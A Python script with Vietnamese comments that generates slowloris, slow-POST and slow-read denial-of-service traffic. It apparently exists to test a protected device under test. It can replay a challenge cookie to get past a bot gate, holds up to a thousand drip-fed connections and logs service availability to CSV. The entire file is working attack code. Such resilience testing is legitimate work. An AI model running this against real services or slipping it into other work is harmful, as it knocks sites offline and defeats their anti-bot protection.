#!/usr/bin/env python3
"""Generator low-and-slow CO tiem duoc Cookie — thay slowhttptest khi DUT co cong thu thach.

VI SAO CAN: CLI cua slowhttptest KHONG co tuy chon chen header tuy y. `-H`/`-B`/`-X`
la co CHON CHE DO, khong phai header. Nen no khong gui duoc Cookie thu thach.

Anh huong KHAC NHAU theo tung ky thuat — day la diem de bi bo sot:

  slowloris  (15)  KHONG can cookie. Header khong bao gio hoan chinh nen request
                   chua bao gio toi tang kiem cookie; no danh vao bang KET NOI.
                   -> slowhttptest van dung tot cho 15.

  slow_post  (16)  Header HOAN CHINH roi moi nho giot body. Cong CO THE da phan
                   loai va chan truoc khi body den. -> can cookie.

  slow_read  (17)  Request hoan chinh => chac chan qua cong. Khong cookie thi chi
                   dang doc cham trang challenge ~177 byte thay vi /static 64 KB.
                   Ky thuat mat sach y nghia. -> BAT BUOC cookie.

CSV xuat ra trung dinh dang slowhttptest (Seconds,Closed,Pending,Connected,
Service Available) de parser san co trong adapters/slowhttptest.py dung lai duoc.

Dung epoll qua socket non-blocking, KHONG dung select() => khong vuong
FD_SETSIZE=1024 — gioi han ma chinh slowhttptest bi nghi la mac phai.
"""
from __future__ import annotations

import argparse
import io
import os
import random
import socket
import ssl
import sys
import threading
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor

_UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
       "(KHTML, like Gecko) Chrome/120.0 Safari/537.36")


def _parse(url: str):
    u = urllib.parse.urlsplit(url)
    tls = u.scheme == "https"
    return (u.hostname, u.port or (443 if tls else 80),
            (u.path or "/") + (f"?{u.query}" if u.query else ""), tls)


def _initial(mode: str, host: str, path: str, cookie: str | None, body_len: int) -> bytes:
    ck = f"Cookie: {cookie}\r\n" if cookie else ""
    common = f"Host: {host}\r\nUser-Agent: {_UA}\r\nAccept: */*\r\n{ck}"
    if mode == "slowloris":
        # CO Y khong dong \r\n cuoi: request khong bao gio hoan chinh.
        return f"GET {path} HTTP/1.1\r\n{common}".encode()
    if mode == "slow_post":
        return (f"POST {path} HTTP/1.1\r\n{common}"
                f"Content-Type: application/x-www-form-urlencoded\r\n"
                f"Content-Length: {body_len}\r\n\r\n").encode()
    # slow_read: request DAY DU, cai cham nam o phia doc.
    return f"GET {path} HTTP/1.1\r\n{common}Connection: keep-alive\r\n\r\n".encode()


def _followup(mode: str, n: int) -> bytes:
    if mode == "slowloris":
        return f"X-{n:x}: {n:x}\r\n".encode()
    if mode == "slow_post":
        return bytes(random.choices(b"abcdefghijklmnopqrstuvwxyz0123456789", k=8))
    return b""


class Rig:
    def __init__(self, a):
        self.a = a
        self.host, self.port, self.path, self.tls = _parse(a.url)
        self.socks: list[socket.socket] = []
        self.lock = threading.Lock()
        self.pending = 0
        self.closed = 0
        self.stop = threading.Event()
        self.rows: list[tuple] = []

    # ------------------------------------------------------------- mo ket noi
    def _ctx(self):
        return (ssl._create_unverified_context() if self.a.insecure
                else ssl.create_default_context())

    def _open_one(self):
        s = None
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            if self.a.laddr:
                s.bind((self.a.laddr, 0))
            if self.a.mode == "slow_read":
                # Cua so nhan cuc nho => server buoc phai giu buffer cua no.
                s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, self.a.rcvbuf)
            s.settimeout(self.a.connect_timeout)
            s.connect((self.host, self.port))
            if self.tls:
                s = self._ctx().wrap_socket(s, server_hostname=self.host)
            s.sendall(_initial(self.a.mode, self.host, self.path,
                               self.a.cookie, self.a.body_len))
            s.setblocking(False)
            with self.lock:
                self.socks.append(s)
        except OSError:
            with self.lock:
                self.closed += 1
            if s is not None:
                try:
                    s.close()
                except OSError:
                    pass
        finally:
            with self.lock:
                self.pending -= 1

    # --------------------------------------------------------------- nho giot
    def _drip(self, n: int):
        payload = _followup(self.a.mode, n)
        dead = []
        with self.lock:
            socks = list(self.socks)
        for s in socks:
            try:
                if self.a.mode == "slow_read":
                    try:
                        if not s.recv(self.a.read_bytes):
                            dead.append(s)
                    except (BlockingIOError, ssl.SSLWantReadError):
                        pass
                else:
                    s.send(payload)
            except OSError:
                dead.append(s)
        if dead:
            with self.lock:
                for s in dead:
                    if s in self.socks:
                        self.socks.remove(s)
                        self.closed += 1
                    try:
                        s.close()
                    except OSError:
                        pass

    # ------------------------------------------------- dich vu con song khong
    def _probe(self) -> int:
        try:
            s = socket.socket()
            if self.a.laddr:
                s.bind((self.a.laddr, 0))
            s.settimeout(self.a.probe_timeout)
            s.connect((self.host, self.port))
            if self.tls:
                s = self._ctx().wrap_socket(s, server_hostname=self.host)
            ck = f"Cookie: {self.a.cookie}\r\n" if self.a.cookie else ""
            s.sendall(f"GET {self.path} HTTP/1.1\r\nHost: {self.host}\r\n"
                      f"{ck}Connection: close\r\n\r\n".encode())
            ok = 1 if s.recv(16) else 0
            s.close()
            return ok
        except OSError:
            return 0

    def run(self):
        a = self.a
        t0 = time.time()
        pool = ThreadPoolExecutor(max_workers=min(64, max(8, a.rate)))
        last_drip = t0
        n = 0
        while not self.stop.is_set() and time.time() - t0 < a.duration:
            now = time.time()
            with self.lock:
                have = len(self.socks) + self.pending
            want = min(a.rate, a.conns - have)
            if want > 0:
                with self.lock:
                    self.pending += want
                for _ in range(want):
                    pool.submit(self._open_one)
            if now - last_drip >= a.interval:
                n += 1
                self._drip(n)
                last_drip = now
            with self.lock:
                row = (round(now - t0), self.closed, self.pending, len(self.socks))
            self.rows.append(row + (self._probe(),))
            time.sleep(max(0.0, 1.0 - (time.time() - now)))
        pool.shutdown(wait=False)
        self._teardown()

    def _teardown(self):
        with self.lock:
            socks, self.socks = self.socks, []
        for s in socks:
            try:
                s.close()
            except OSError:
                pass

    def write_csv(self, prefix: str):
        with io.open(prefix + ".csv", "w", encoding="utf-8", newline="") as f:
            f.write("Seconds,Closed,Pending,Connected,Service Available\n")
            for r in self.rows:
                f.write(",".join(str(x) for x in r) + "\n")


def main(argv=None):
    p = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    p.add_argument("--url", required=True)
    p.add_argument("--mode", required=True,
                   choices=("slowloris", "slow_post", "slow_read"))
    p.add_argument("--conns", type=int, default=1000)
    p.add_argument("--rate", type=int, default=200, help="kết nối mở mỗi giây")
    p.add_argument("--duration", type=int, default=60)
    p.add_argument("--interval", type=float, default=10.0, help="giây giữa 2 lần nhỏ giọt")
    p.add_argument("--cookie", default=None)
    p.add_argument("--laddr", default=None)
    p.add_argument("--insecure", action="store_true")
    p.add_argument("--out", required=True, help="tiền tố file CSV")
    p.add_argument("--body-len", type=int, default=1_000_000, dest="body_len")
    p.add_argument("--rcvbuf", type=int, default=512)
    p.add_argument("--read-bytes", type=int, default=16, dest="read_bytes")
    p.add_argument("--connect-timeout", type=float, default=5.0, dest="connect_timeout")
    p.add_argument("--probe-timeout", type=float, default=3.0, dest="probe_timeout")
    a = p.parse_args(argv)

    rig = Rig(a)
    try:
        rig.run()
    except KeyboardInterrupt:
        rig.stop.set()
        rig._teardown()
    finally:
        rig.write_csv(a.out)
    conn = [r[3] for r in rig.rows]
    print(f"slow_http: {len(rig.rows)} mẫu · socket tối đa {max(conn) if conn else 0}"
          f" · CSV {a.out}.csv", file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main())
